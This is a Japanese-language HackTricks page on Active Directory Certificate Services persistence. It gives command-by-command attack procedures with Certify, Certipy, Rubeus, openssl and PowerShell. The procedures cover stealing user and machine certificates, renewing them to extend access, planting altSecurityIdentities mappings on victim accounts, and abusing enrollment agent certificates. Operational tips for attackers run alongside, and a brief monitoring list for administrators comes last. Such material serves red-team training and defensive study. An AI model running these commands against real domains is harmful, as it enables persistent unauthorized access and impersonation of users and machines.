# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>AD CSアカウントの永続化

{{#include ../../../banners/hacktricks-training.md}}

**優れた研究のうち、アカウントの永続化に関する章を簡潔にまとめたものです。[https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>証明書を使ったアクティブユーザーの認証情報窃取について – PERSIST1

ドメイン認証を可能にする証明書をユーザーが要求できる状況では、攻撃者はこの証明書を要求して窃取し、ネットワーク上での永続性を維持できます。既定では、Active Directory の `User` テンプレートはこのような要求を許可しますが、無効になっている場合もあります。<sup>[[3]](#references)[[7]](#references)</sup>

[Certify](https://github.com/GhostPack/Certify) または [Certipy](https://github.com/ly4k/Certipy) を使って、クライアント認証を許可する有効なテンプレートを検索し、証明書を要求できます。

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

証明書の強みは、有効期間内であれば、パスワードが変更されても、その証明書に紐づくユーザーとして認証できることです。

PEM を PFX に変換して、TGT の取得に使用できます。

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> 注: 他の手法（THEFT セクションを参照）と組み合わせると、証明書ベースの認証により、LSASS に触れることなく、また権限昇格していないコンテキストからでも、永続的なアクセスが可能になります。

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>証明書を使ったマシンの永続化 – PERSIST2

攻撃者がホスト上で昇格した権限を持っている場合、既定の `Machine` テンプレートを使って、侵害したシステムのマシンアカウントに証明書を登録できます。マシンとして認証すると、ローカルサービスに対する S4U2Self が可能になり、ホスト上で長期的な永続性を確保できます。<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>証明書の更新による永続性の延長 – PERSIST3

証明書テンプレートの有効期間と更新期間を悪用すると、攻撃者は長期的なアクセスを維持できます。以前発行された証明書とその秘密鍵を持っていれば、有効期限が切れる前に更新して、新しい有効期間の長い認証情報を取得できます。その際、元のプリンシパルに紐づく追加の要求記録を残さずに済みます。<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> 運用上のヒント: 攻撃者が保有する PFX ファイルの有効期間を追跡し、早めに更新してください。更新によって、新しい証明書に最新の SID マッピング拡張機能が含まれることもあり、より厳格な DC のマッピングルール下でも使用可能な状態を維持できます（次のセクションを参照）。

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>明示的な証明書マッピング（altSecurityIdentities）の設定 – PERSIST4

対象アカウントの `altSecurityIdentities` 属性に書き込める場合、攻撃者が管理する証明書をそのアカウントに明示的にマッピングできます。これはパスワード変更後も維持され、強力なマッピング形式を使えば、最新の DC の適用ルール下でも機能します。<sup>[[2]](#references)</sup>

大まかな流れ:

1. 自分が管理するクライアント認証証明書を取得または発行する（例: 自分自身として `User` テンプレートに登録する）。
2. 証明書から強力な識別子（Issuer+Serial、SKI、または SHA1-PublicKey）を抽出する。
3. その識別子を使って、被害者プリンシパルの `altSecurityIdentities` に明示的なマッピングを追加する。
4. 自分の証明書で認証する。DC は明示的なマッピングを介して、その証明書を被害者に対応付ける。

強力な Issuer+Serial マッピングを使う例（PowerShell）:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

続いて PFX で認証します。Certipy は TGT を直接取得します。

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>強力な`altSecurityIdentities`マッピングの構築

実際には、**Issuer+Serial**と**SKI**のマッピングが、攻撃者が保有する証明書から構築しやすい強力な形式です。これは、**2025年2月11日**以降、DCの既定値が**完全な強制**となり、弱いマッピングが信頼できなくなるため重要です。<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

説明
- 強力なマッピング形式のみを使用してください：`X509IssuerSerialNumber`、`X509SKI`、または`X509SHA1PublicKey`。弱い形式（Subject/Issuer、Subjectのみ、RFC822メールアドレス）は非推奨であり、DCポリシーによってブロックされる場合があります。
- このマッピングは**ユーザー**オブジェクトと**コンピューター**オブジェクトの両方で機能するため、コンピューターアカウントの`altSecurityIdentities`への書き込み権限があれば、そのマシンとして永続的にアクセスできます。
- 証明書チェーンは、DCが信頼するルートまで構築できなければなりません。NTAuthに登録されたエンタープライズCAは通常信頼されますが、一部の環境ではパブリックCAも信頼されています。
- DCにSmart Card Logon EKUがない場合や、`KDC_ERR_PADATA_TYPE_NOSUPP`が返される場合、PKINITが失敗しても、Schannel認証は永続化に引き続き有効です。

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>2025年以降の`Issuer/SID`明示的マッピング

**Windows Server 2022以降**で、**2025年9月9日**のセキュリティ更新プログラムを適用したドメインコントローラーでは、Microsoftにより、永続化に適したもう1つの強力な明示的マッピング形式が追加されました。同じCAからの証明書の再発行後も有効なためです。<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

運用上、これは従来の強力な形式とは次のように異なります。
- `Issuer+Serial`は**特定の1枚の証明書**に固定されます。
- `SKI` / `SHA1-PUKEY`は**1つの鍵ペア**に固定されます。
- `Issuer/SID`は**発行CAと対象のSID**に固定されるため、同じCAから更新または再発行された証明書も、`altSecurityIdentities`を書き換えることなく引き続き機能します。

要件と注意事項
- ログオン時に提示する証明書には、SIDセキュリティ拡張に対象アカウントのSIDが実際に含まれている必要があります。
- SID拡張を省略する`ESC9` / `ESC16`形式の証明書には、この形式は役立ちません。その場合は`Issuer+Serial`、`SKI`、または`SHA1-PUKEY`を使用してください。

弱い明示的マッピングと攻撃経路について詳しくは、以下を参照してください：


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>永続化としての登録エージェント – PERSIST5

有効なCertificate Request Agent/Enrollment Agent証明書を取得すると、ユーザーに代わってログオン可能な新しい証明書を自由に発行でき、エージェントのPFXを永続化トークンとしてオフラインで保管できます。悪用の手順：<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

この永続化を排除するには、エージェント証明書を失効させるか、テンプレートのアクセス許可を取り消す必要があります。

運用上の注意
- 最新の`Certipy`バージョンは`-on-behalf-of`と`-renew`の両方に対応しているため、Enrollment AgentのPFXを保有する攻撃者は、元の対象アカウントに再度アクセスすることなく、エンドエンティティ証明書を発行し、後から更新できます。<sup>[[4]](#references)</sup>
- PKINITベースのTGT取得ができない場合でも、発行された代理証明書は、`certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`を使用したSchannel認証に利用できます。<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>PKINITが失敗した場合に、永続化された証明書を使用する

DCにスマートカードログオン対応の証明書がない場合、PKINITによる証明書ログオンは `KDC_ERR_PADATA_TYPE_NOSUPP` で失敗することがあります。しかし、これによって永続化の手段が**使えなくなるわけではありません**。同じPFXは、Schannel認証によるLDAPアクセスには引き続き使用できることがよくあります。<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

これは、Linux/macOSから操作を続け、[シャドウ資格情報](../acl-persistence-abuse/shadow-credentials.md)の追加や書き込み可能な委任属性の編集など、ほかのディレクトリ永続化アクションにつなげられるため、特にPERSIST4/PERSIST5の後に有用です。

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>2025年の強力な証明書マッピングの強制適用：永続化への影響

Microsoft KB5014754により、ドメインコントローラーで強力な証明書マッピングの強制適用が導入されました。**2025年2月11日**以降、DCでは弱い／曖昧なマッピングに対して、既定で**完全強制**が適用されます。また、**2025年9月9日**のセキュリティ更新プログラム以降、パッチ適用済みのDCでは従来の互換モードへのフォールバックがサポートされなくなりました。<sup>[[1]](#references)</sup> 実際には、次の影響があります。

- SIDマッピング拡張がない2022年より前の証明書は、DCが完全強制モードの場合、暗黙的マッピングに失敗することがあります。攻撃者は、AD CS経由で証明書を更新してSID拡張を取得するか、`altSecurityIdentities`に強力な明示的マッピングを設定する（PERSIST4）ことで、アクセスを維持できます。
- 強力な形式（`Issuer+Serial`、`SKI`、`SHA1-PUKEY`、および最新のDCでの`Issuer/SID`）を使用する明示的マッピングは引き続き機能します。弱い形式（Issuer/Subject、Subjectのみ、RFC822）はブロックされる可能性があるため、永続化には使用しないでください。
- 弱いマッピングがまだ機能しているように見える場合は、信頼できる長期的な永続化経路ではなく、未パッチまたは構成が異なるDCに接続していると考えてください。
- SID拡張を抑制する`ESC9` / `ESC16`型の証明書発行経路では、`Issuer/SID`が使用できなくなるため、フォールバックとして強力なマッピングを使うか、通常のテンプレートで更新することが、実用的な永続化の選択肢になります。

管理者は次の項目を監視し、アラートを設定してください。
- `altSecurityIdentities`の変更、および登録エージェント証明書とユーザー証明書の発行／更新。
- 代理申請や通常と異なる更新パターンに関するCAの発行ログ。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoftサポート – KB5014754：Windowsドメインコントローラーにおける証明書ベース認証の変更](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – ADCS ESC14の悪用手法](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [GhostPack/Certify Wiki – アカウントの永続化手法](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Certipy Wiki – コマンドリファレンス](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – PKINITがサポートされていない場合の証明書を使った認証](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – 新しいIssuer/SID AltSecIDの紹介](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned：Active Directory Certificate Servicesの悪用](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
